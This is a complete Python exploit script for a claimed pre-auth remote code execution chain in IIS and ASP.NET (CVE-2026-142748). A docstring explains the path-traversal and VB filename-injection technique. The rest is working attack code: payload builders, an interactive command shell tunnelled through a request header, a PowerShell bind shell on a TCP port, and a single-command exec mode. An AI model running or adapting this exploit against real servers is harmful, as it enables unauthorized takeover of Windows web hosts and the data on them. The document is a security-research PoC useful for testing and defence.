#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NemesIIS PoC - pre-auth RCE in IIS + ASP.NET Framework (CVE-2026-142748)

The chain (see https://www.slcyber.io/research/nemesiis-writeup):

  1. ASP.NET legacy path handling (Switch.System.IO.UseLegacyPathHandling)
     treats "...", "....", etc. as "..".  ASP.NET's safe IsSuspiciousPhysicalPath
     check is skipped when the path contains a ':' beyond position 2, so a
     leading colon forces the unsafe, hand-rolled traversal check.
  2. The cookieless-session ISAPI filter (aspnet_filter.dll) rewrites
     "/(X(...))/..." and keeps a stale pointer to the start of the query.
     When a ".." backup is followed by "?", part of the query string becomes
     path info ("\\..\\.."), bypassing HTTP.sys path validation.
  3. The resulting physical path is a WinSxS DCS-compressed default.aspx.
     ASP.NET compiles any .aspx without a Language declaration as VB.NET and
     embeds the pre-normalization filename in a #ExternalSource pragma
     without escaping.  Curly quotes (U+201C/U+201D) are valid in filenames
     but act as VB string delimiters, so the filename injects VB code.
  4. The injected code lands in a Shared Sub New (type initializer) inside the
     generated page class.  The page is compiled and instantiated before the
     later PathInfo normalization throws, so the code runs pre-auth.

Payload constraints discovered on the lab box:

  * The injected segment must be <= 255 characters (NTFS component limit).
    At 256 chars IIS/ASP.NET returns 404; a longer segment is rejected by
    HTTP.sys with 400.
  * Do NOT put a literal '+' in the URL segment: it breaks the stale-query
    path/query split and the request 404s.  Use String.Concat() instead of
    VB's '+'.
  * Do NOT put a literal '&' in the path: HTTP.sys rejects it with 400.
  * Characters that cannot appear in the segment (/, \\, ", <, >, |, ?, *, %,
    and ':' except the leading colon) are built at runtime with ChrW().
  * VB string literals use U+201C/U+201D; VB line breaks use U+2028.
  * "+" is also why the URL payload only encodes space, '#', U+201C, U+201D
    and U+2028; everything else is sent literally.

Usage:

  # interactive shell over the exploit (default)
  python nemesiis_poc.py --target http://172.21.192.56

  # persistent PowerShell bind shell (state survives between commands)
  python nemesiis_poc.py --target http://172.21.192.56 --mode bindshell ^
      --bind-port 4444

  # one command, non-interactive
  echo whoami /all | python nemesiis_poc.py --target http://172.21.192.56

  # safe one-shot probe: injects a response header, no process execution
  python nemesiis_poc.py --target http://172.21.192.56 --mode probe

  # single RCE command, output written to C:\\Windows\\Temp\\<out>
  python nemesiis_poc.py --target http://172.21.192.56 --mode exec --cmd hostname

The interactive shell keeps arbitrary command text out of the 255-char filename
by sending it in the X-C request header:

  * page 1 (type initializer) runs
        cmd.exe /c <X-C header>
    and waits for the process to exit.  The header itself carries the
    redirection:  <command> > "%TEMP%\\o" 2>&1
  * page 2 (type initializer) writes %TEMP%\\o to the response body and calls
    Response.End(), so the shell reads the command output over plain HTTP.

CWD is tracked client-side: each command is prefixed with
`cd /d "<cwd>" >nul 2>&1 &&`, and a `cd` command is resolved by running
`cd /d "<path>" && cd` and parsing the resulting path.  Each request gets a
fresh nonce, because a compiled page's type initializer only runs once.

Every single-shot run also appends a random comment nonce to the injected
filename.  The nonce changes the virtual path, forcing ASP.NET to recompile the
page and rerun the type initializer; otherwise the cached page would not
execute the payload again.
"""

from __future__ import annotations

import argparse
import base64
import http.client
import random
import re
import socket
import string
import sys
import time
from urllib.parse import urlsplit

U2028 = "\u2028"          # VB line separator, valid in a filename
LQ = "\u201c"             # left double quotation mark, doubles as VB "
RQ = "\u201d"             # right double quotation mark, doubles as VB "

# WinSxS page on the lab host (Windows Server 2025, .NET 4.8).
# There is an identical x86 copy under x86_netfx4-... if needed.
DEFAULT_WINSXS = (
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_"
    "4.0.15912.0_none_a9a412720117039d"
)

S_RUN = "s" * 42          # path-info padding from the writeup
NUM_DOTDOT = 14           # "\.." segments that ride in the stale query

# The forbidden set for the decoded filename component.  ':' is allowed only
# as the very first character (it forces the unsafe legacy path check).
FORBIDDEN = re.compile(r'[\x00-\x1f\x7f/\\"<>|?*%&+]')

# PowerShell script for --mode bindshell.  It is base64-encoded (UTF-16LE) and
# passed to powershell -EncodedCommand through the X-C header, so none of its
# special characters ever touch the URL.  __PORT__ and __MARKER__ are replaced
# per run.  The marker lets the client know when a command's output is done.
BIND_SHELL_PS = r'''
$ErrorActionPreference="SilentlyContinue"
[Console]::OutputEncoding=[Text.Encoding]::UTF8
$OutputEncoding=[Text.Encoding]::UTF8
$listener=New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any,__PORT__)
$listener.Start()
while($true){
  $client=$listener.AcceptTcpClient()
  $stream=$client.GetStream()
  $reader=New-Object System.IO.StreamReader($stream)
  $writer=New-Object System.IO.StreamWriter($stream)
  $writer.AutoFlush=$true
  $writer.WriteLine("NemesIIS PowerShell bind shell ready")
  while($true){
    $line=$reader.ReadLine()
    if($null -eq $line){break}
    if($line.Trim() -eq "exit"){$writer.WriteLine("__MARKER__");$client.Close();$listener.Stop();return}
    try{$out=Invoke-Expression $line 2>&1 | Out-String}catch{$out=($_ | Out-String)}
    if($out){$writer.Write($out)}
    $writer.WriteLine("__MARKER__")
  }
  $client.Close()
}
'''


def build_tail(winsxs: str) -> str:
    """Return the fixed traversal + WinSxS + path/query-confusion tail."""
    tail = (
        "/.../.../.../.../.../.../.../.../"
        f"Windows/WinSxS/{winsxs}/default.aspx/"
        + S_RUN
        + "/..?"
        + (r"\.." * NUM_DOTDOT)
        + "?x"
    )
    assert tail.count("/...") == 8
    assert tail.count("\\..") == NUM_DOTDOT
    return tail


def encode_component(text: str) -> str:
    """Percent-encode only the characters HTTP.sys/IIS insist on."""
    return (
        text.replace(" ", "%20")
        .replace("#", "%23")
        .replace(LQ, "%E2%80%9C")
        .replace(RQ, "%E2%80%9D")
        .replace(U2028, "%E2%80%A8")
    )


def validate_component(text: str) -> None:
    if len(text) > 255:
        raise SystemExit(
            f"payload component is {len(text)} chars; the NTFS limit is 255. "
            "Shorten the command or use a shorter output name."
        )
    if FORBIDDEN.search(text):
        bad = FORBIDDEN.search(text).group(0)
        raise SystemExit(f"payload contains a forbidden character: {bad!r}")
    if ":" in text[1:]:
        raise SystemExit("payload contains ':' after the first character")


def build_probe_payload(nonce: str) -> str:
    """Inject Shared Sub New that sets X-Marker and ends the response."""
    lines = [
        ":\u201d,1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        f"r.Headers({LQ}X-Marker{RQ})={LQ}hackedhacked{RQ}",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return U2028.join(lines) + nonce


def build_exec_payload(command: str, out_name: str, nonce: str) -> str:
    """
    Inject Shared Sub New that runs:
        cmd.exe /c <command> > C:\\Windows\\Temp\\<out_name>

    '>' and '\\' are built with ChrW(62)/ChrW(92) so they never appear in the
    filename component.  String.Concat avoids VB's '+' operator.
    """
    cmd_expr = (
        f"System.Diagnostics.Process.Start({LQ}cmd{RQ},"
        f"String.Concat(ChrW(47),{LQ}c {command}{RQ},"
        f"ChrW(62),ChrW(92),{LQ}Windows{RQ},"
        f"ChrW(92),{LQ}Temp{RQ},"
        f"ChrW(92),{LQ}{out_name}{RQ}))"
    )
    lines = [
        ":\u201d,1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        cmd_expr,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return U2028.join(lines) + nonce


def build_cmd_payload(nonce: str, wait: bool = True) -> str:
    """
    Type initializer that runs the command line supplied in the X-C header.

        cmd.exe /c <X-C header>

    The header carries the output redirection itself, so the VB code only has
    to concatenate "/c " with the header value.  A header can contain any
    character a cmd.exe command line can (slashes, quotes, pipes, '&', '>', ...),
    which is what makes a real interactive shell possible despite the 255-char
    filename limit.  WaitForExit() (default) makes sure %TEMP%\\o is complete
    before the request returns; wait=False is used to start long-running
    background processes such as the PowerShell bind shell.
    """
    wait_expr = ".WaitForExit()" if wait else ""
    cmd_expr = (
        f"System.Diagnostics.Process.Start({LQ}cmd{RQ},"
        f"String.Concat(ChrW(47),{LQ}c {RQ},"
        f"HttpContext.Current.Request.Headers({LQ}X-C{RQ})))"
        f"{wait_expr}"
    )
    lines = [
        ":\u201d,1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        cmd_expr,
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return U2028.join(lines) + nonce


def build_read_payload(nonce: str) -> str:
    """
    Type initializer that writes %TEMP%\\o to the response body and ends it.

    Response.Write + Response.End run in the type initializer, before the
    later PathInfo exception, so the client gets HTTP 200 with the command
    output as the body.
    """
    lines = [
        ":\u201d,1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        f"r.Write(IO.File.ReadAllText(String.Concat(IO.Path.GetTempPath(),{LQ}o{RQ})))",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]
    return U2028.join(lines) + nonce


def exploit_path(payload: str, winsxs: str) -> str:
    return "/(X(A))/" + encode_component(payload) + build_tail(winsxs)


def random_nonce() -> str:
    return "".join(random.choice(string.ascii_lowercase + string.digits)
                   for _ in range(8))


def send(target: str, path: str, timeout: float, extra_headers=None):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https"):
        raise SystemExit("--target must start with http:// or https://")
    host = parts.hostname
    port = parts.port or (443 if parts.scheme == "https" else 80)
    if parts.scheme == "https":
        conn = http.client.HTTPSConnection(host, port, timeout=timeout)
    else:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)

    # putrequest writes the path verbatim: no dot-segment normalization.
    conn.putrequest("GET", path, skip_accept_encoding=True)
    conn.putheader("Connection", "close")
    for name, value in (extra_headers or {}).items():
        conn.putheader(name, value)
    conn.endheaders()
    resp = conn.getresponse()
    body = resp.read()
    headers = resp.getheaders()
    conn.close()
    return resp.status, headers, body


def run_shell(args) -> int:
    """
    Interactive shell over the exploit channel.

    For every command:
      1. an injected page runs `cmd.exe /c <X-C header>` and waits;
      2. a second injected page returns %TEMP%\\o in the HTTP response body.
    """
    cwd: str | None = None

    def exploit_request(payload: str, headers=None):
        validate_component(payload)
        path = exploit_path(payload, args.winsxs)
        return send(args.target, path, args.timeout, headers)

    def execute(user_cmd: str):
        nonlocal cwd
        runner = f'cd /d "{cwd}" >nul 2>&1 && {user_cmd}' if cwd else user_cmd
        # The header is the complete cmd.exe command line.  %TEMP% is expanded
        # by cmd and matches IO.Path.GetTempPath() in the read page.  The outer
        # parentheses make one redirect apply to the whole '&' chain, so
        # "cmd1 & cmd2" captures both outputs.
        header = (
            '(del "%TEMP%\\o" >nul 2>&1 & chcp 65001>nul & '
            + runner
            + ') > "%TEMP%\\o" 2>&1'
        )
        try:
            header.encode("latin-1")
        except UnicodeEncodeError:
            print("[!] command contains non-Latin-1 characters; HTTP headers "
                  "cannot carry them")
            return None

        try:
            exploit_request(build_cmd_payload(random_nonce()), {"X-C": header})
        except Exception as exc:  # noqa: BLE001 - shell must survive
            if isinstance(exc, TimeoutError) or "timed out" in str(exc).lower():
                print("[!] command timed out; the server-side process may "
                      "still be running")
            else:
                print(f"[!] command request failed: {exc}")
                return None

        try:
            status, resp_headers, body = exploit_request(
                build_read_payload(random_nonce())
            )
        except Exception as exc:  # noqa: BLE001
            print(f"[!] output read failed: {exc}")
            return None

        hdict = {k.lower(): v for k, v in resp_headers}
        if status != 200:
            print(f"[!] output read returned HTTP {status}"
                  f" {hdict.get('server', '')}".rstrip())
            return None
        return body.decode("utf-8", "replace")

    print("[*] NemesIIS interactive shell (exploit channel only)")
    print(f"[*] target: {args.target}")
    print("[*] each command runs via cmd.exe /c; cwd is tracked client-side")
    print("[*] type 'exit' or 'quit' to leave\n")

    ident = execute("whoami")
    if ident and ident.strip():
        print(f"[*] command execution as: {ident.strip()}\n")

    while True:
        prompt = f"nemesiis {cwd}> " if cwd else "nemesiis> "
        try:
            line = input(prompt)
        except EOFError:
            print()
            break
        except KeyboardInterrupt:
            print()
            continue

        raw = line.strip()
        if not raw:
            continue
        low = raw.lower()
        if low in ("exit", "quit"):
            break

        # Track cd client-side; cmd /c does not preserve state between requests.
        if low == "cd" or low.startswith("cd "):
            arg = raw[2:].strip()
            if arg.lower().startswith("/d "):
                arg = arg[3:].strip()
            if len(arg) >= 2 and arg[0] == arg[-1] == '"':
                arg = arg[1:-1]
            if not arg:
                out = execute("cd")
                if out is None:
                    continue
                first = out.strip().splitlines()[0] if out.strip() else ""
                if re.match(r"^[A-Za-z]:\\", first):
                    cwd = first
                    print(first)
                elif out:
                    print(out, end="" if out.endswith("\n") else "\n")
                continue

            out = execute(f'cd /d "{arg}" && cd')
            if out is None:
                continue
            first = out.strip().splitlines()[0] if out.strip() else ""
            if re.match(r"^[A-Za-z]:\\", first):
                cwd = first
                print(first)
            elif out:
                print(out, end="" if out.endswith("\n") else "\n")
            continue

        out = execute(raw)
        if out is not None:
            if out:
                print(out, end="" if out.endswith("\n") else "\n")
            else:
                print("[no output]")

    print("[*] shell closed")
    return 0


def run_bind_shell(args) -> int:
    """
    Start a persistent PowerShell bind shell through the exploit and connect.

    The launcher payload does not call WaitForExit(), so the HTTP request
    returns while powershell.exe keeps listening.  The PowerShell session is
    persistent: cwd, variables and environment changes survive between
    commands.  The listener stops when the client sends 'exit'.
    """
    host = urlsplit(args.target).hostname
    marker = "__NEMESIS_" + random_nonce().upper() + "__"
    script = (
        BIND_SHELL_PS.replace("__PORT__", str(args.bind_port))
        .replace("__MARKER__", marker)
    )
    encoded = base64.b64encode(script.encode("utf-16-le")).decode("ascii")
    launch_cmd = (
        f"powershell -NoProfile -NonInteractive -EncodedCommand {encoded}"
    )

    payload = build_cmd_payload(random_nonce(), wait=False)
    validate_component(payload)
    path = exploit_path(payload, args.winsxs)

    print(f"[*] launching PowerShell bind shell on {host}:{args.bind_port} "
          f"({len(encoded)}-char encoded command)")
    try:
        status, _, _ = send(args.target, path, args.timeout,
                            {"X-C": launch_cmd})
        print(f"[*] launcher request returned HTTP {status}")
    except Exception as exc:  # noqa: BLE001 - the listener may still be up
        print(f"[!] launcher request: {exc} (continuing)")

    sock = None
    for _ in range(30):
        try:
            sock = socket.create_connection((host, args.bind_port), timeout=2)
            break
        except OSError:
            time.sleep(0.5)
    if sock is None:
        print(f"[-] could not connect to {host}:{args.bind_port}")
        print("    port blocked/in use, or powershell.exe failed to start")
        return 2

    sock.settimeout(args.timeout)
    print("[*] connected; persistent PowerShell session")
    print("[*] type 'exit' to close the shell and stop the listener\n")

    buf = b""
    try:
        while b"\n" not in buf:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buf += chunk
        banner, _, buf = buf.partition(b"\n")
        if banner.strip():
            print("[*] " + banner.decode("utf-8", "replace").strip())
    except socket.timeout:
        print("[!] connected, but no banner arrived")

    marker_b = marker.encode("ascii")
    try:
        while True:
            try:
                line = input("PS> ")
            except EOFError:
                print()
                break
            except KeyboardInterrupt:
                print()
                continue
            if not line.strip():
                continue
            if line.strip().lower() in ("exit", "quit"):
                try:
                    sock.sendall(b"exit\n")
                except OSError:
                    pass
                break

            try:
                sock.sendall(line.encode("utf-8") + b"\n")
            except OSError as exc:
                print(f"[!] send failed: {exc}")
                break

            try:
                while marker_b not in buf:
                    try:
                        chunk = sock.recv(4096)
                    except socket.timeout:
                        print(f"[!] still waiting for output after "
                              f"{args.timeout:.0f}s (Ctrl+C aborts)")
                        continue
                    if not chunk:
                        break
                    buf += chunk
            except KeyboardInterrupt:
                print("\n[!] interrupted locally; the remote command may still "
                      "be running")
                break

            out, sep, buf = buf.partition(marker_b)
            text = out.decode("utf-8", "replace")
            if text.strip():
                print(text.rstrip("\r\n"))
            buf = buf.lstrip(b"\r\n")
            if not sep:
                print("[!] connection closed")
                break
    finally:
        try:
            sock.close()
        except OSError:
            pass

    print("[*] bind shell closed")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(
        description="NemesIIS (CVE-2026-142748) IIS/ASP.NET pre-auth RCE PoC"
    )
    ap.add_argument("--target", required=True, help="e.g. http://172.21.192.56")
    ap.add_argument("--winsxs", default=DEFAULT_WINSXS,
                    help="WinSxS aspnet_webadmin directory name (default: lab box)")
    ap.add_argument("--mode",
                    choices=("shell", "bindshell", "probe", "exec"),
                    default="shell",
                    help="shell = interactive cmd.exe over the exploit "
                         "(default); bindshell = persistent PowerShell "
                         "bind shell; probe = X-Marker header; exec = "
                         "single cmd.exe command")
    ap.add_argument("--bind-port", type=int, default=4444,
                    help="TCP port for --mode bindshell (default: 4444)")
    ap.add_argument("--cmd", default="whoami",
                    help="simple cmd.exe command for exec mode")
    ap.add_argument("--out", default="pwn.txt",
                    help="output file name under C:\\Windows\\Temp")
    ap.add_argument("--nonce", default=None,
                    help="override the random cache-busting comment")
    ap.add_argument("--timeout", type=float, default=60.0)
    ap.add_argument("--verbose", action="store_true", help="print the full URL")
    args = ap.parse_args()

    if args.mode == "shell":
        return run_shell(args)
    if args.mode == "bindshell":
        if not 1 <= args.bind_port <= 65535:
            raise SystemExit("--bind-port must be between 1 and 65535")
        return run_bind_shell(args)

    if args.mode == "exec":
        if not re.fullmatch(r"[A-Za-z0-9 ._-]+", args.cmd):
            raise SystemExit(
                "--cmd may contain only letters, digits, space, '.', '_' and '-' "
                "(other characters cannot be embedded in the 255-char segment)"
            )
        if not re.fullmatch(r"[A-Za-z0-9._-]+", args.out):
            raise SystemExit("--out may contain only letters, digits, '.', '_' and '-'")

    nonce = args.nonce
    if nonce is None:
        nonce = "".join(random.choice(string.ascii_lowercase + string.digits)
                        for _ in range(8))
    if not re.fullmatch(r"[A-Za-z0-9]+", nonce):
        raise SystemExit("--nonce must be alphanumeric")

    if args.mode == "probe":
        payload = build_probe_payload(nonce)
    else:
        payload = build_exec_payload(args.cmd, args.out, nonce)

    validate_component(payload)

    path = "/(X(A))/" + encode_component(payload) + build_tail(args.winsxs)
    url = args.target.rstrip("/") + path

    if args.verbose:
        print(f"[*] URL ({len(url)} chars):\n{url}\n")
    print(f"[*] payload component: {len(payload)} chars (limit 255)")
    print(f"[*] request URL: {len(url)} chars")

    try:
        status, headers, body = send(args.target, path, args.timeout)
    except Exception as exc:  # noqa: BLE001 - PoC surfaces the raw error
        print(f"[-] request failed: {exc}")
        return 1

    hdict = {k.lower(): v for k, v in headers}
    print(f"[*] HTTP {status} {hdict.get('server', '')}"
          f" {hdict.get('x-aspnet-version', '')}".rstrip())
    if args.verbose:
        print("[*] response headers:")
        for k, v in headers:
            print(f"    {k}: {v}")

    text = body.decode("utf-8", "replace")

    if args.mode == "probe":
        marker = hdict.get("x-marker")
        if marker == "hackedhacked":
            print("[+] VULNERABLE: injected VB code executed (X-Marker: hackedhacked)")
            return 0
        print("[-] X-Marker header not present; exploit failed")
        print(text[:600])
        return 2

    # exec mode: a 500 with the PathInfo exception is expected - the page type
    # initializer runs before that exception is thrown.
    expected = "Cannot use a leading .. to exit above the top directory."
    out_path = rf"C:\Windows\Temp\{args.out}"
    if expected in text:
        print("[+] injected page compiled; type initializer ran before the "
              "PathInfo exception")
    elif status == 500:
        print("[!] HTTP 500 received, but the expected PathInfo exception was "
              "not in the body (customErrors may be On)")
    else:
        print(f"[-] unexpected HTTP {status}; payload probably did not compile")
        print(text[:600])
        return 2

    print(f"[*] command: cmd.exe /c {args.cmd} > {out_path}")
    print(f"[*] output written on the target: {out_path}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
